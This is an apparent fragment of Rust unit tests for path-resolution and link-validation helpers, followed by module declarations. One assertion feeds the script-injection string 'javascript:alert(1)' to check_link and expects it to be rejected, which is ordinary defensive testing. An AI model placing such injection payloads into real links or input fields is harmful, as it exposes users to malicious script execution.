    assert_eq!(relative_dir(Path::new("docs/README.md"), Path::new("docs/img")).unwrap(), "img");
    assert_eq!(relative_dir(Path::new("README.md"), Path::new("a/../b")).unwrap(), "b");
    assert!(relative_dir(Path::new("README.md"), Path::new(if cfg!(windows) { "C:\\fora" } else { "/fora" })).is_err());
    assert!(check_link("https://app.molosk.com/painel").is_ok());
    assert!(check_link("javascript:alert(1)").is_err() && check_link("https://a b").is_err());
}

mod control;
mod data;
mod flow;
mod iac;
mod profile;
mod quality;
mod resources;
mod security;
mod structure;
mod variants;
